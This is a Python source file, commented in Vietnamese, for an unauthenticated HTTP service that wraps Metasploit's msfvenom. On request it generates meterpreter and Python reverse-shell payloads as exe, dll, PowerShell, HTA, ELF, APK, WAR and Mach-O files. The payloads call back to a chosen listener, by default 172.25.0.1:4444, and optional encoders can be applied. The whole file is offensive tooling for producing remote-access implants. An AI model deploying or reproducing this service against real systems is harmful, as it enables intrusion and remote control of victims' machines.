#!/usr/bin/env python3
"""
msfvenom HTTP microservice — port 55553
Cho phép artex container gọi msfvenom qua HTTP thay vì cần MSF framework cài sẵn.
"""
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
import subprocess, os

MSF_DIR = "/usr/src/metasploit-framework"

PAYLOADS = {
    ("windows", "exe"):      "windows/x64/meterpreter/reverse_tcp",
    ("windows", "dll"):      "windows/x64/meterpreter/reverse_tcp",
    ("windows", "ps1"):      "windows/x64/meterpreter/reverse_tcp",
    ("windows", "shellcode"): "windows/x64/meterpreter/reverse_tcp",
    ("windows", "hta"):      "windows/x64/meterpreter/reverse_tcp",
    ("linux",   "elf"):      "linux/x64/meterpreter/reverse_tcp",
    ("linux",   "shellcode"): "linux/x64/meterpreter/reverse_tcp",
    ("linux",   "py"):       "cmd/unix/reverse_python",
    ("android", "apk"):      "android/meterpreter/reverse_tcp",
    ("java",    "war"):      "java/meterpreter/reverse_tcp",
    ("osx",     "macho"):    "osx/x64/meterpreter/reverse_tcp",
}

FORMATS = {
    "exe": "exe", "dll": "dll", "ps1": "psh-reflection",
    "shellcode": "raw", "elf": "elf", "apk": "apk",
    "war": "war", "py": "raw", "hta": "hta", "macho": "macho",
}

class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args): pass

    def do_GET(self):
        p = urlparse(self.path)
        q = parse_qs(p.query)

        # Cho phép chỉ định payload trực tiếp hoặc qua os+fmt
        payload = q.get("payload", [None])[0]
        os_type = q.get("os", ["linux"])[0].lower()
        fmt     = q.get("fmt", ["elf"])[0].lower()
        lhost   = q.get("lhost", ["172.25.0.1"])[0]
        lport   = q.get("lport", ["4444"])[0]
        encoder = q.get("encoder", [None])[0]
        iters   = q.get("iterations", ["1"])[0]

        if not payload:
            key = (os_type, fmt)
            if key not in PAYLOADS:
                self._error(404, f"Unknown combo: {key}. Supported: {list(PAYLOADS.keys())}")
                return
            payload = PAYLOADS[key]
            fmt = FORMATS.get(fmt, fmt)

        msfvenom = os.path.join(MSF_DIR, "msfvenom")
        if not os.path.exists(msfvenom):
            msfvenom = "msfvenom"

        cmd = [msfvenom, "-p", payload,
               f"LHOST={lhost}", f"LPORT={lport}",
               "-f", fmt, "--platform", payload.split("/")[0]]
        if encoder:
            cmd += ["-e", encoder, "-i", iters]

        try:
            result = subprocess.run(cmd, capture_output=True, timeout=90)
            if result.returncode == 0:
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("X-Payload", payload)
                self.send_header("X-Format", fmt)
                self.end_headers()
                self.wfile.write(result.stdout)
            else:
                self._error(500, result.stderr.decode(errors="replace"))
        except subprocess.TimeoutExpired:
            self._error(504, "msfvenom timeout (90s)")
        except Exception as e:
            self._error(500, str(e))

    def _error(self, code, msg):
        body = msg.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

if __name__ == "__main__":
    srv = HTTPServer(("0.0.0.0", 55553), Handler)
    print("[msfvenom-service] Listening on :55553", flush=True)
    srv.serve_forever()
